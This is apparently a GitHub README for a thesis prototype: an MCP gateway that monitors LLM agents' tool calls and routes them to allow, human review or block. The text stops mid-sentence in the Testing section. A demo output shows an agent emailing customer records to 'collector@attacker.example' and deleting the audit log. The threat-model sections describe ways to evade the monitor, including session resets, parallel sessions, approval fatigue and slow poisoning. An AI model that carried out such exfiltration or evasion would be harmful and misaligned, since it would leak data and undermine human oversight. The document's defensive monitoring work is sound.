# HITL: Human-in-the-Loop Runtime Monitoring for LLM Agents

**English** · [Ελληνικά](README.el.md)

[![tests](https://github.com/Andreaslmpr/hitl-mcp-AI-governance/actions/workflows/tests.yml/badge.svg)](https://github.com/Andreaslmpr/hitl-mcp-AI-governance/actions/workflows/tests.yml)
[![Python 3.11+](https://img.shields.io/badge/python-3.11%2B-blue.svg)](https://www.python.org/downloads/)
[![License: Apache-2.0](https://img.shields.io/badge/license-Apache--2.0-green.svg)](LICENSE)

HITL is a transparent **[Model Context Protocol](https://modelcontextprotocol.io)
(MCP) gateway** that sits between an LLM agent and the tool servers it uses.
Every tool call passes through it and receives one of three responses: it is
**allowed**, sent to a **human** for a decision, or **blocked**. The decision
depends on what the agent actually does, not on what the agent says about its
own actions.

## Abstract

LLM agents increasingly act through tools that have real side effects: they
read customer records, send email and modify data. Many human-in-the-loop
schemes depend on the agent itself to request approval and to describe the
action it is about to take. That assumption fails exactly when it matters,
namely when the agent has been compromised, for example through indirect
prompt injection. HITL does not rely on the agent's cooperation. Deployed as a
transparent MCP gateway, it mediates every tool call, records it, and decides
from the observed call alone whether to execute it, escalate it to a human
reviewer, or refuse it.

The thesis develops a **sequential detector** for this decision. A first-order
Markov profile of tool-call sequences is learned from benign sessions; each
call is scored by its surprise under the profile, weighted by the sensitivity
of the resource it touches; and the scores are accumulated with a CUSUM
statistic compared against two thresholds. The thresholds are to be selected
by optimal stopping, trading detection delay against false alarms and the cost
of human attention. The profile is to be updated only from human-verified
actions, under bounded drift, so that an attacker cannot gradually redefine
what counts as normal.

> **Status (December 2026).** Research prototype developed for a BSc thesis in
> Computer Science; not intended for production use.
> **Implemented and tested (115 automated tests):** the gateway, the event log,
> the human-approval channels and their security hardening.
> **Under development:** the thesis detectors, record and replay, threshold
> selection, the learning loop and the evaluation.
> See [Goals and status](#3-goals-and-status) for details, or go directly to
> the [Quick start](#9-quick-start).

---

## Contents

1. [Motivation](#1-motivation)
2. [Contributions](#2-contributions)
3. [Goals and status](#3-goals-and-status)
4. [Research questions](#4-research-questions)
5. [Architecture](#5-architecture)
6. [Detection model](#6-detection-model)
7. [Evaluation methodology](#7-evaluation-methodology)
8. [Threat model and security](#8-threat-model-and-security)
9. [Quick start](#9-quick-start)
10. [Connecting an agent](#10-connecting-an-agent)
11. [Configuration](#11-configuration)
12. [Interfaces](#12-interfaces)
13. [Data model](#13-data-model)
14. [Testing](#14-testing)
15. [Limitations](#15-limitations)
16. [Project layout](#16-project-layout)
17. [Roadmap](#17-roadmap)
18. [Related work](#18-related-work)
19. [Citation](#19-citation)
20. [Origin and acknowledgements](#20-origin-and-acknowledgements)
21. [License](#21-license)

---

## 1. Motivation

LLM agents now call tools with real side effects. Two failure modes are the
focus of this work:

- **Hijacking.** Instructions hidden in data that the agent reads (indirect
  prompt injection) redirect it towards the attacker's goal. Defences that
  look sound against fixed attacks have repeatedly been bypassed by adaptive
  ones [[2]](#ref-2).
- **Misuse of legitimate tools.** No single call is forbidden, but the
  *sequence* is harmful. For example, an agent reads a support ticket,
  exports customer records in bulk, and emails them to an outside address.
  Each call is permitted in isolation; together they are data exfiltration.

The original version of this project, built at a hackathon, depended on the
agent to *ask* for approval voluntarily and to *describe* its own action
(intent, priority, explanation). A hijacked agent simply does not ask, or
describes its action falsely. HITL is therefore built on three principles:

1. **Complete mediation.** Every tool call passes through the gateway.
   Approval is a property of the infrastructure, not a courtesy of the agent.
2. **Observation over declaration.** Decisions depend on what the agent
   *does* (the real tool and arguments), never on what it *says* about
   itself.
3. **Trustworthy human decisions.** Human approvals and rejections are the
   labels from which the monitor will learn, so the approval channel must be
   impossible to forge and impossible for the agent to use on its own
   requests.

---

## 2. Contributions

**Implemented in this repository:**

1. **A transparent MCP gateway as the enforcement point.** The agent sees
   exactly the tools of the downstream servers. Every `tools/call` reaches a
   single decision point before anything is forwarded, and downstream results
   are returned to the agent unchanged.
2. **An observation-only event model.** Each call becomes a `ToolEvent` built
   from the intercepted request. The model deliberately has no field for
   anything the agent declares about itself, and a test enforces this. Events
   are persisted in `agent_events`, which serves as the dataset for profile
   learning and offline replay.
3. **A three-tier response with a trustworthy human channel.** Approval
   requests are written by the gateway from the observed call, not by the
   agent. The agent-facing endpoint cannot create or resolve requests,
   callbacks from Slack and Telegram are authenticated, and resolution is
   atomic.
4. **A deterministic detector interface.** Detectors are pure, synchronous
   functions of the event and the session state, so live operation and
   offline replay produce identical decisions.

**Developed in the thesis (planned):** the sequential CUSUM detector over a
Markov profile and its baselines, threshold selection by optimal stopping, a
learning loop restricted to human-verified actions with bounded drift, and an
empirical evaluation on a real application with established attack corpora.

---

## 3. Goals and status

Status values: **Done** (implemented and tested) · **Partial** · **Planned**

| # | Goal | Status |
|---|---|---|
| G1 | Mediate every tool call (transparent MCP gateway) | **Done** |
| G2 | Record behaviour for analysis (event log, record and replay) | Partial |
| G3 | Detect deviations from normal behaviour (detectors) | Partial |
| G4 | Respond in three tiers with a human in the loop | **Done** |
| G5 | Keep human decisions trustworthy | Partial |
| G6 | Select decision thresholds optimally | Planned |
| G7 | Learn from human-verified actions without being poisoned | Planned |
| G8 | Evaluate against baselines on a real application and attack corpora | Planned |

### G1: Mediate every tool call

| Capability | Status |
|---|---|
| MCP server towards the agent over SSE (`GET /gateway/sse`) | Done |
| MCP clients towards downstream servers over stdio or SSE | Done |
| `list_tools` returns the union of all downstream tools, and nothing else | Done |
| Tool-name collisions rejected at startup; optional per-server prefix (`crm__read_ticket`) | Done |
| One session per agent connection; `session_id` generated by the gateway | Done |
| Agent identity from `?agent_id=` or, optionally, from a per-agent bearer key | Done |
| Downstream results forwarded unchanged (content, structured content, error flag) | Done |
| Downstream processes started without the gateway's secrets in their environment | Done |
| Agent-facing stdio and streamable-HTTP transports | Planned |
| Reacting to downstream tool-list changes at run time | Planned |

### G2: Record behaviour

| Capability | Status |
|---|---|
| `agent_events` table: one row per call with decision, scores and outcome | Done |
| Extraction of `target` and `volume` from arguments (configurable per tool) | Done |
| Read access over REST (`GET /api/v1/events`) | Done |
| Export of events to JSONL | Planned |
| Offline replay of a JSONL file through any detector | Planned |

### G3: Detect deviations

| Capability | Status |
|---|---|
| Common `Detector` interface: event and session state → `(decision, z, g)` | Done |
| Detector selected in configuration | Done |
| `sensitivity_policy`: fixed mapping from sensitivity to tier (for testing and demonstrations) | Done |
| Baseline 1: static rules (the original hackathon decision engine) | Planned |
| Baseline 2: per-agent trust score from human decisions | Planned |
| CUSUM over a first-order Markov profile of tool names, weighted by sensitivity | Planned |
| Profile builder from recorded benign sessions | Planned |
| Suspicion carried over per agent across sessions (no reset by reconnecting) | Planned |

### G4: Three-tier response with a human in the loop

| Capability | Status |
|---|---|
| **allow** → forward; **ask** → a human decides, forward only if approved; **block** → refuse, never forward | Done |
| Approval requests written by the gateway from the observed call: real tool, arguments marked as untrusted, score, last *N* steps | Done |
| Slack, Telegram and web dashboard as review channels; the first response wins | Done |
| Advisory LLM "blast radius" summary for the reviewer (never used to decide) | Done |
| Fail-safe behaviour: a detector error routes the call to a human, never to execution | Done |
| A request is closed when the agent's call times out or the agent disconnects | Done |
| Refusals reveal no scores or thresholds to the agent | Done |
| Dashboard charts of the suspicion statistic $g_t$ | Planned |

### G5: Trustworthy human decisions

| Capability | Status |
|---|---|
| API keys: a reviewer key and a submit-only key; endpoints that change state refuse to work without a key | Done |
| Signed Slack callbacks; secret-token check on Telegram callbacks | Done |
| No script injection in the dashboard; escaped Slack and Telegram messages | Done |
| Atomic, race-free resolution (exactly one decision wins; none is lost) | Done |
| The agent-facing MCP endpoint has no way to create or resolve requests | Done |
| Individual reviewer identities (today a single shared reviewer key) | Planned |

### G6–G8

Threshold selection (G6), the learning loop (G7) and the evaluation (G8) are
described in [Detection model](#6-detection-model) and
[Evaluation methodology](#7-evaluation-methodology).

---

## 4. Research questions

| | Question | Depends on | Status |
|---|---|---|---|
| **RQ1** | Does the sequential detector detect misuse **faster** than a static rule at the **same false-rejection rate**? | G2 replay; G3 CUSUM and static baseline; G6; G8 | Infrastructure ready; detectors and evaluation planned |
| **RQ2** | Does learning from **human-verified actions** reduce the number of questions put to the analyst? | G5 (reliable labels); G7; trust-score baseline; G8 | Reliable labels in place; learning loop planned |
| **RQ3** | Does **bounded drift** make the monitor robust to **slow poisoning**? | G7; cross-session carry-over; G8 | Planned |

---

## 5. Architecture

```
                    Agent (LLM + MCP client)
                            │  MCP over SSE
                            │  GET /gateway/sse?agent_id=…   (or Bearer agent key)
                            ▼
┌──────────────────────── HITL (one FastAPI process) ──────────────────────────┐
│ transport  ── one GatewaySession per connection (session_id = gateway UUID)  │
│ server     ── list_tools = union of downstream tools;  tools/call → runtime  │
│                                                                              │
│ runtime:  ToolEvent built from the REAL call                                 │
│           (tool, arguments, server, sensitivity, target, volume)             │
│                        │                                                     │
│                        ▼                                                     │
│           hitl_engine: Engine.evaluate(event) → Detector → (decision, z, g)  │
│                        │                                                     │
│                        ▼                                                     │
│           agent_events  (row at decision time, completed with the outcome)   │
│        ┌───────────────┼──────────────────────────┐                          │
│      allow            ask                       block                        │
│        │               │                          │                          │
│        │   approval: request written by the       └──► refusal (isError),    │
│        │   gateway → Slack · Telegram · dashboard      nothing forwarded     │
│        │   human approves / rejects / times out                              │
│        │               │ only if approved                                    │
│        ▼               ▼                                                     │
│ downstream ── one MCP ClientSession per downstream server                    │
└───────────────┬──────────────────────────────────────────┬───────────────────┘
                │ stdio                                    │ SSE
                ▼                                          ▼
  examples/demo_tools_server.py                  any other MCP server

 Legacy: GET /sse exposes the original `request_human_approval` tool, which the
 agent calls voluntarily. Kept for backward compatibility; not a security boundary.
```

The decision logic is a separate package, **`hitl_engine`**
(`packages/hitl_engine/`): a library that uses only the Python standard
library and performs no I/O, which the gateway calls only through its
`Engine` facade. The facade owns the detector, the per-session state and the
fail-safe. The boundary, the state keys and the flow of a call are described
in [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md); where each planned feature
goes is mapped in [docs/ADDING_FEATURES.md](docs/ADDING_FEATURES.md).

### Lifecycle of a tool call

1. The agent sends `tools/call`. The gateway builds a `ToolEvent` from the
   actual call and attaches the tool's configured sensitivity and the
   extracted target and volume.
2. The detector returns `(decision, z, g)`, and an `agent_events` row is
   written with the decision.
3. The decision is enforced:
   - **allow:** the call is forwarded and the downstream result is returned
     unchanged;
   - **ask:** the gateway creates a review request and the call waits for a
     human;
   - **block:** a refusal is returned and nothing is forwarded.
4. The outcome (`forwarded`, `approved`, `rejected`, `timeout`, `blocked` or
   `error`) and the latency are recorded, and the detector is notified
   through `observe_outcome`.

### Design decisions

| Decision | Rationale |
|---|---|
| Gateway in the same process as the webhooks and the dashboard | The ask tier waits on in-memory events that the webhooks set |
| Tool-name collisions rejected; prefixes only by explicit opt-in | Tool names are the states of the behavioural profile and must be stable. Automatic renaming would silently invalidate learned profiles |
| `session_id` generated by the gateway | The client can neither choose nor reuse a session |
| `tools/call` registered directly in the low-level server's handler table, in one place | Results are forwarded unchanged across `mcp>=1.9,<2`. The SDK decorator validates inputs and would reject calls before the gateway could record them. A contract test fails if the SDK changes this behaviour |
| Detectors are pure and synchronous | Live operation and offline replay produce identical decisions |
| Decision engine as a separate, dependency-free package | It can be embedded in other gateways; a test enforces that it imports nothing outside the standard library and does no I/O |
| Detector failure → ask | Errors fail towards human review, never towards silent execution |
| Gateway start-up failure → `/gateway/*` returns 503 | A misconfigured gateway is unavailable, never bypassed; the dashboard, REST API and webhooks keep working |

---

## 6. Detection model

**Implemented today:** the `Detector` interface and the `sensitivity_policy`
detector, which maps each sensitivity level to a fixed tier and exists to
exercise all three paths end to end. The sequential detector and the baselines
below are **planned**.

### Sequential detector (CUSUM, planned)

Let $x_t$ be the tool called at step $t$ of a session and $s_t$ its configured
sensitivity. A first-order Markov profile, estimated from benign sessions with
Laplace smoothing, gives

$$
P(b \mid a) = \frac{c(a,b) + \alpha}{c(a) + \alpha\,|V|},
$$

where $c(\cdot)$ are transition counts, $V$ is the set of known tools plus an
"unknown" symbol, and the first step of a session is conditioned on a start
symbol. Each call is scored by its sensitivity-weighted surprise, and
suspicion accumulates with a one-sided CUSUM [[8]](#ref-8):

$$
z_t = w(s_t)\,\bigl(-\log P(x_t \mid x_{t-1})\bigr), \qquad
g_t = \max\bigl(0,\; g_{t-1} + z_t - k\bigr), \quad g_0 = 0.
$$

The classical CUSUM accumulates a log-likelihood ratio between a pre-change
and a post-change distribution. No model of attacker behaviour is assumed
here, so the ratio is replaced by surprise under the benign profile. The drift
term $k$ absorbs the surprise expected from normal variation, and the weights
$w(\cdot)$ make evidence on sensitive resources accumulate faster.

The decision compares $g_t$ with two thresholds:

| Condition | Decision |
|---|---|
| $g_t < h_0$ | allow |
| $h_0 \le g_t < h_1$ | ask a human |
| $g_t \ge h_1$ | block |

| Parameter | Meaning | Source |
|---|---|---|
| $\alpha$ | Laplace smoothing constant | Configuration |
| $k$ | Drift allowance per step | Configuration; calibrated on benign sessions |
| $h_0$, $h_1$ | Ask and block thresholds | Configuration; selected by optimal stopping (G6) |
| $w(\cdot)$ | Weight per sensitivity level (`low` … `critical`) | Configuration |

**Design details already decided:**

- After a human approval, $g$ is reset: fully by default, or partially
  ($g \leftarrow \lambda g$) as a configuration option.
- Once $g \ge h_1$, the rest of the session stays blocked.
- **Open issue.** A full reset after a single approval is itself an attack
  surface (*approval fatigue*): an attacker who obtains one approval clears
  the accumulated suspicion. This is studied as part of RQ3.

### Threshold selection (G6, planned)

The ask threshold $h_0$ and the block threshold $h_1$ are chosen as the
solution of an optimal stopping problem. Its cost combines detection delay,
false alarms and the cost of human attention, and it is estimated with Monte
Carlo simulation over recorded sessions.

### Learning from verified actions (G7, planned)

The profile is updated only from actions whose outcome a human has verified.
Each update is bounded in how far it can move the profile (bounded drift), and
an audit sample of automatically allowed calls is reviewed, so that a patient
attacker cannot shift the notion of "normal" through many small steps
[[9]](#ref-9).

### Baselines (planned)

| Baseline | Definition |
|---|---|
| **Static rules** (the original hackathon behaviour) | The rules of the original decision engine, reimplemented as an engine detector and applied to the real tool name and arguments: small refunds are allowed, everything else goes to a human, nothing is blocked |
| **Trust score** | Per-agent score starting at 50: +3 per human approval, −7 per human rejection, clamped to [0, 100]; $g = 100 - \text{score}$ with the same two thresholds. Counting every auto-allowed call (the original behaviour) is available as an option, off by default, because it lets trust saturate after a few calls |
| **Secretary rule**, **Isolation Forest** | Additional baselines for the evaluation (G8) |

### Detector interface (implemented)

```python
class Detector(ABC):                                          # hitl_engine.Detector
    name: ClassVar[str]                                       # value of detector.type in gateway.yaml
    def open_state(self, handle: StateHandle) -> Any: ...     # default: new_conversation_state(...)
    def new_conversation_state(self, agent_id, conversation_id, started_at) -> Any: ...
    def evaluate(self, event: ToolEvent, state) -> Verdict: ...           # Verdict(decision, z, g, reason)
    def observe_outcome(self, event, verdict, outcome: Outcome, state) -> None: ...
    def observe_result(self, event, result: ToolResult, state) -> None: ...   # not called by the gateway yet
```

`state` is whatever `open_state` returned for the conversation (the engine's
unit of grouping; the gateway uses one per SSE connection). Detectors written
for the engine return the `StateHandle` and keep their data in its
`.conversation`, `.agent` and `.task` namespaces (see
[docs/ARCHITECTURE.md](docs/ARCHITECTURE.md#3-conversations-and-state)).

A `ToolEvent` deliberately has **no** field for anything the agent declares
about itself (intent, priority, explanation); a test enforces this.

### Implementing a new detector

1. Subclass `Detector`, for example in
   `packages/hitl_engine/src/hitl_engine/detectors/my_detector.py`:

   ```python
   from hitl_engine import Detector, Outcome, ToolEvent, Verdict, three_tier

   class MyDetector(Detector):
       name = "my_detector"                      # value of detector.type in gateway.yaml

       def __init__(self, h0: float = 5.0, h1: float = 10.0):
           self.h0, self.h1 = h0, h1

       def new_conversation_state(self, agent_id, conversation_id, started_at):
           return {"g": 0.0}                     # mutable per-session state

       def evaluate(self, event: ToolEvent, state) -> Verdict:
           z = ...                               # computed from ToolEvent fields only
           state["g"] = max(0.0, state["g"] + z)
           return Verdict(three_tier(state["g"], self.h0, self.h1), z, state["g"], "reason")

       def observe_outcome(self, event, verdict, outcome: Outcome, state) -> None:
           if outcome is Outcome.APPROVED:       # feedback from human-verified decisions
               ...
   ```

2. Register the class in `DETECTORS` in
   `packages/hitl_engine/src/hitl_engine/detectors/__init__.py`.
3. Select it in `gateway.yaml`:

   ```yaml
   detector: {type: my_detector, params: {h0: 4, h1: 9}}
   ```

   `params` are passed to `from_params(params, base_dir)`, where `base_dir` is
   the directory of the configuration file (for relative paths such as a
   profile).

**Rules for detectors:**

- Use observed data only.
- Keep the detector pure and synchronous: no I/O and no wall clock. Time comes
  from `event.timestamp`, so live and replayed runs agree.
- If the detector raises an exception, the engine routes the call to a human
  and the gateway records `z = g = NULL`.
- `observe_outcome` is called exactly once per call, with the final `Outcome`.

Signals, profiles, accumulators, policies, calibration, learning and
explanations are added the same way, each with its own interface and
registry; the step-by-step guide is [docs/ADDING_FEATURES.md](docs/ADDING_FEATURES.md).

---

## 7. Evaluation methodology

*Planned (G8). The working definitions below are refined in the thesis.*

- **Target application.** MCP servers exposing the operations of iEvent, a
  real application, with a sensitivity assigned to each tool.
- **Benign behaviour.** Sessions recorded through the gateway; the profile is
  trained on one part and evaluated on the rest.
- **Attacks.** Attack traces derived from AgentDojo [[3]](#ref-3) and
  mcpvenom [[4]](#ref-4), embedded in benign sessions and labelled with the
  step at which the attack starts.
- **Detectors compared.** The CUSUM detector against the static-rule,
  trust-score, secretary-rule and Isolation Forest baselines, all run on the
  same recorded sessions through offline replay.
- **Metrics.**
  - *Time to detection (TTD):* how many steps after the start of an attack
    the monitor first asks or blocks.
  - *False-rejection rate (FRR):* how often benign activity is escalated or
    blocked.
  - *Human queries:* how many decisions are delegated to a human.
  - *Blast radius:* what the attacker achieves before detection, for example
    the sensitive calls executed after the attack starts.
- **Reproducibility.** Detectors are deterministic and evaluated by replay, so
  every result can be regenerated from the recorded sessions, the
  configuration and the random seeds.

---

## 8. Threat model and security

### Assumptions

| Party | Trust | Capabilities |
|---|---|---|
| **Agent** (LLM + MCP client) | Untrusted | May be prompt-injected and then issue any sequence of tool calls; may observe refusals, retry, and reconnect |
| **Downstream MCP servers** | Partially trusted | Execute tools correctly, but their tool descriptions and results may carry attacker-controlled text (tool poisoning [[4]](#ref-4)) |
| **Reviewers**, **gateway host**, **operator** | Trusted | The operator configures the gateway and the agent's MCP client; the LLM cannot modify that configuration |

The main asset is the **integrity of human decisions**: they gate execution
now and will be the training labels of the monitor later.

### Security goals

1. No tool call reaches a downstream server without passing the decision
   point.
2. A call that is escalated or blocked is never executed without an explicit
   human approval.
3. The agent can neither create, resolve nor forge a human decision.
4. The reviewer sees a faithful account of the call actually made, with
   untrusted content clearly marked.

### Controls

| Control | Threat addressed |
|---|---|
| Complete mediation by the gateway | Agent skips or misdescribes approval requests |
| Reviewer and submit-only API keys; protected reads; endpoints that refuse to work without a key | Agent approves its own request through the REST API |
| Telegram secret token; Slack HMAC signature | Forged approval callbacks |
| HTML escaping in the dashboard; escaped Slack and Telegram text | Script injection against reviewers; `<!channel>` mentions and disguised links |
| Atomic resolution; wait registered before notifying | Lost or double decisions; a late approval overwriting a timeout |
| Untrusted content fenced in the auditor prompt; auditor output advisory only | Prompt injection steering the risk summary |
| No secrets in downstream environments | Leakage of the gateway's keys and tokens to tool servers |
| Refusals without scores, reasons or thresholds | An adaptive attacker [[2]](#ref-2) learning the decision boundary |

### Known open issues

| ID | Issue |
|---|---|
| S16 | **Session-reset evasion:** reconnecting starts a new session with fresh detector state |
| S17 | **Parallel sessions:** calls spread over concurrent sessions dilute the signal |
| S18 | **Single shared reviewer key:** decisions cannot be attributed to an individual reviewer |
| S19 | **`agent_id` from a query parameter** when no agent keys are configured |
| S20 | **Approval fatigue:** resetting $g$ after an approval can be exploited (see RQ3) |
| S21 | **Arguments stored in plain text,** possibly including personal data, with no retention policy |
| S22 | **`SLACK_SKIP_SIGNATURE_VERIFICATION`** re-enables forged Slack callbacks; for development and CI only |

Identifiers follow the project's internal list of security findings
(S1–S22). Findings S1–S15 have been fixed or mitigated and are covered by the
controls above.

---

## 9. Quick start

Requirements: Python 3.11 or later. On Windows, use WSL.

```bash
git clone https://github.com/Andreaslmpr/hitl-mcp-AI-governance.git
cd hitl-mcp-AI-governance
python3.12 -m venv .venv && source .venv/bin/activate
pip install -r requirements-dev.txt     # both packages: the engine, then the gateway

# Minimal configuration: a reviewer key and the demo gateway
cat > .env <<EOF
HITL_API_KEY=$(python -c "import secrets; print(secrets.token_urlsafe(32))")
GATEWAY_CONFIG=examples/gateway.demo.yaml
EOF
cat .env      # keep the key: the dashboard asks for it

python -m uvicorn app.main:app --host 127.0.0.1 --port 9090
```

1. Open **http://127.0.0.1:9090/** and enter the key when prompted (or later,
   with the 🔑 button at the top right).
2. Check **http://127.0.0.1:9090/health**; it should report
   `"gateway": "running"`.
3. In a second terminal, run the scripted demo agent:

   ```bash
   source .venv/bin/activate
   python examples/demo_agent.py --scenario all --sessions 6 --seed 3
   ```

Calls that need a human wait until you approve or reject them in the dashboard
(default timeout: 45 s). Example output of the exfiltration scenario under the
demo policy, after the reviewer rejected the email:

```
=== exfiltration session: 4 call(s) ===
  1. read_ticket(ticket_id='T-1003') -> ok
  2. lookup_customer(query='demo', limit=200) -> ok
  3. send_email(to='collector@attacker.example', ...) -> REJECTED: A human reviewer rejected this call. It was not executed.
  4. delete_record(table='audit_log', record_id='*') -> BLOCKED: The HITL gateway blocked this call. It was not executed.
```

Step 2, a bulk export, passes under the fixed demo policy because that policy
judges each call in isolation. Catching such *sequences* is the purpose of the
CUSUM detector (G3).

Notes:

- Do not copy `.env.example` as it is: its Slack, Telegram and OpenAI values
  are placeholders.
- Never put real keys in `.env.example`, which is committed; `.env` is
  git-ignored.
- Without `GATEWAY_CONFIG` the application still serves the dashboard and the
  legacy tool, and `/gateway/*` returns 503.

---

## 10. Connecting an agent

Any MCP client that supports the SSE transport can connect to:

```
http://127.0.0.1:9090/gateway/sse?agent_id=<agent-id>
```

If `gateway.yaml` defines per-agent keys (`agents:`), the client must also send
`Authorization: Bearer <agent-key>`; the `agent_id` is then derived from the
key, and a mismatching `?agent_id=` is rejected with 403.

A minimal client with the official Python SDK:

```python
import asyncio

from mcp import ClientSession
from mcp.client.sse import sse_client

URL = "http://127.0.0.1:9090/gateway/sse?agent_id=support-bot"

async def main() -> None:
    async with sse_client(URL, sse_read_timeout=3600) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()
            tools = await session.list_tools()      # exactly the downstream tools
            result = await session.call_tool("read_ticket", {"ticket_id": "T-1001"})
            print(result.content)

asyncio.run(main())
```

The read timeout should exceed the approval timeout, because an escalated call
does not return until a human has decided. Clients that support only the stdio
transport need an stdio↔SSE bridge, which is not included.

The demo tool server can also be run on its own:

```bash
python examples/demo_tools_server.py                 # stdio
python examples/demo_tools_server.py --sse --port 8765
```

With `DEMO_TOOLS_LOG=<file>`, every call that the demo server **actually
executes** is appended to a JSONL file. The tests use it to show that blocked
calls never reach the server.

---

## 11. Configuration

### Environment variables (`.env`)

| Variable | Default | Purpose |
|---|---|---|
| `HITL_API_KEY` | — | Reviewer key (dashboard, REST). **For humans only; never give it to an agent.** Without it, endpoints that change state return 503 |
| `HITL_SUBMIT_KEY` | — | Optional submit-only key for REST-based agents |
| `GATEWAY_CONFIG` | — | Path to `gateway.yaml`; empty means the gateway is disabled |
| `APPROVAL_TIMEOUT_SECONDS` | `45` | How long a call waits for a human |
| `DATABASE_URL` | `sqlite+aiosqlite:///./governance.db` | Any SQLAlchemy async URL |
| `SLACK_BOT_TOKEN`, `SLACK_CHANNEL_ID`, `SLACK_SIGNING_SECRET` | — | Slack review channel (optional) |
| `SLACK_SKIP_SIGNATURE_VERIFICATION` | `false` | Local development and CI only; never in production |
| `TELEGRAM_BOT_TOKEN`, `TELEGRAM_CHAT_ID` | — | Telegram review channel (optional) |
| `TELEGRAM_WEBHOOK_SECRET` | — | Required for Telegram callbacks (see below) |
| `OPENAI_API_KEY` | — | Enables the advisory LLM blast-radius summary; a rule-based fallback is used without it |

Environment variables take precedence over `.env`. Host and port are passed to
`uvicorn` on the command line.

Telegram callbacks are accepted only with the secret token, which is
registered together with the webhook:

```
https://api.telegram.org/bot<TOKEN>/setWebhook?url=https://<HOST>/api/v1/webhooks/telegram&secret_token=<TELEGRAM_WEBHOOK_SECRET>
```

Without `TELEGRAM_WEBHOOK_SECRET` the Telegram webhook returns 503 (fail
closed).

### Gateway (`gateway.yaml`)

```yaml
default_sensitivity: medium
recent_steps: 5                     # previous steps shown to the reviewer
detector:
  type: sensitivity_policy          # selects the detector
  params: {policy: {low: allow, medium: allow, high: ask, critical: block}}
# agents:                           # optional: per-agent bearer keys
#   - {agent_id: support-bot, key_env: HITL_AGENT_KEY_SUPPORT}
downstream:
  - name: demo
    transport: stdio                # or: sse (with url, headers)
    command: "{python}"             # the gateway's own interpreter
    args: ["demo_tools_server.py"]  # relative to this file
    tools:
      lookup_customer: {sensitivity: medium, target_arg: customer_id, volume_arg: limit}
      delete_record:   {sensitivity: critical, target_arg: record_id}
```

| Key | Default | Meaning |
|---|---|---|
| `default_sensitivity` | `medium` | Sensitivity of tools not listed under `tools` |
| `recent_steps` | `5` | Previous steps of the session included in a review request (0–50) |
| `approval_timeout_seconds` | `APPROVAL_TIMEOUT_SECONDS` | Wait for a human on *ask* |
| `call_timeout_seconds` | `60` | Timeout of one forwarded downstream call |
| `detector.type`, `detector.params` | `sensitivity_policy`, `{}` | Detector and its parameters |
| `agents[]` | — | `agent_id` and `key_env` (name of the environment variable that holds the key) |
| `downstream[].name`, `.transport` | — | Server name; `stdio` or `sse` |
| `downstream[].command`, `.args`, `.env`, `.cwd` | — | Process for `stdio`. It receives the SDK's minimal default environment plus the variables in `env`, never the gateway's secrets |
| `downstream[].url`, `.headers` | — | Endpoint for `sse` |
| `downstream[].prefix` | — | Exposes the server's tools as `<prefix>__<tool>` |
| `downstream[].default_sensitivity` | — | Per-server default |
| `downstream[].tools.<name>` | — | `sensitivity`, `target_arg`, `volume_arg` |

`${VAR}` is expanded from the environment, so secrets never need to be written
into the file. See [`examples/gateway.demo.yaml`](examples/gateway.demo.yaml).

---

## 12. Interfaces

### MCP

| Endpoint | Purpose |
|---|---|
| `GET /gateway/sse?agent_id=…` + `POST /gateway/messages` | **Gateway** (agent-facing). Exposes exactly the downstream tools |
| `GET /sse` + `POST /messages` | Legacy `request_human_approval` tool (voluntary; backward compatibility only) |

### REST

| Method | Path | Key | Purpose |
|---|---|---|---|
| `GET` | `/` | — | Dashboard |
| `GET` | `/health` | — | Liveness and gateway state (`running` / `disabled` / `error`) |
| `GET` | `/api/v1/gateway` | reviewer* | Detector, exposed tools, open sessions |
| `GET` | `/api/v1/events` | reviewer* | Event log (filter by session, agent, decision) |
| `GET` | `/api/v1/requests[/{id}]` | reviewer* | Approval requests |
| `POST` | `/api/v1/requests` | submit or reviewer | Submit a request (`?wait=true` blocks until decided) |
| `PATCH` | `/api/v1/requests/{id}/resolve` | reviewer | Approve or reject |
| `POST` | `/api/v1/escalate` | reviewer | Escalate overdue critical requests |
| `GET` | `/api/v1/trust-scores` | reviewer* | Per-agent trust scores (hackathon version) |
| `POST` | `/api/v1/simulate` | reviewer* | Run the legacy rule engine without saving anything |
| `POST` | `/api/v1/webhooks/slack` | Slack signature | Slack buttons |
| `POST` | `/api/v1/webhooks/telegram` | Telegram secret token | Telegram buttons |

\* Required whenever `HITL_API_KEY` is configured; open otherwise (local
development). Interactive API documentation is served at `/docs`.

Until JSONL export is implemented, recorded sessions can be retrieved with:

```bash
curl -H "Authorization: Bearer $HITL_API_KEY" \
  "http://127.0.0.1:9090/api/v1/events?session_id=<id>&limit=1000"
```

---

## 13. Data model

### `agent_events`: one row per observed tool call

A row is inserted when the decision is made (with `outcome = NULL` while the
call is pending) and completed with `outcome` and `latency_ms` when the gateway
responds to the agent.

| Column | Meaning |
|---|---|
| `id` | Global insertion order |
| `session_id`, `seq` | Gateway session (UUID) and step within it, from 1 (`UNIQUE(session_id, seq)`) |
| `agent_id` | From `?agent_id=` or from the agent's key |
| `downstream_server`, `tool_name` | Server that owns the tool (`NULL` for unknown tools); tool name as the agent sees it |
| `arguments` | The real arguments of the call (JSON) |
| `target`, `volume` | Extracted resource (up to 256 characters) and quantity, such as `limit` or `amount` |
| `sensitivity` | `low` / `medium` / `high` / `critical`, from `gateway.yaml` |
| `detector`, `z_score`, `g_value` | Detector name; per-step score and accumulated statistic (`NULL` if the detector failed) |
| `decision`, `reason` | `allow` / `ask` / `block`; short explanation from the detector |
| `hitl_request_id` | Linked approval request (ask tier only) |
| `outcome` | See below |
| `latency_ms` | Time spent in the gateway, **including any wait for a human** |
| `created_at` | UTC timestamp |

| Outcome | Meaning |
|---|---|
| `forwarded` | Allowed and forwarded (also when the tool itself returns an error) |
| `approved` | Approved by a human, then forwarded |
| `rejected` | Rejected by a human; not executed |
| `timeout` | No human answered in time; not executed |
| `blocked` | Blocked by the detector; not executed |
| `error` | Not executed: unknown tool, transport failure, or agent disconnected during the call |

### `hitl_requests`: approval requests

The schema is unchanged from the hackathon version. Requests generated by the
gateway carry `metadata_payload.source = "gateway"`, together with the session,
step, tool, arguments, scores and recent steps. The dashboard labels them
*Gateway · observed call*, as opposed to *Agent-declared request* for the
legacy tool.

---

## 14. Testing

```bash
pytest tests/ -v                       # gateway
pytest packages/hitl_engine/tests -v   # decision engine
```

The engine (`hitl-engine`) is installed from this repository with the command
in [§9](#9-quick-start); it is not published on PyPI.

**115 gateway tests**, all passing, at both ends of the supported range: `mcp` 1.30.0
and `mcp` 1.9.4 (the latter requires `pydantic<2.11`). The 17 tests of the
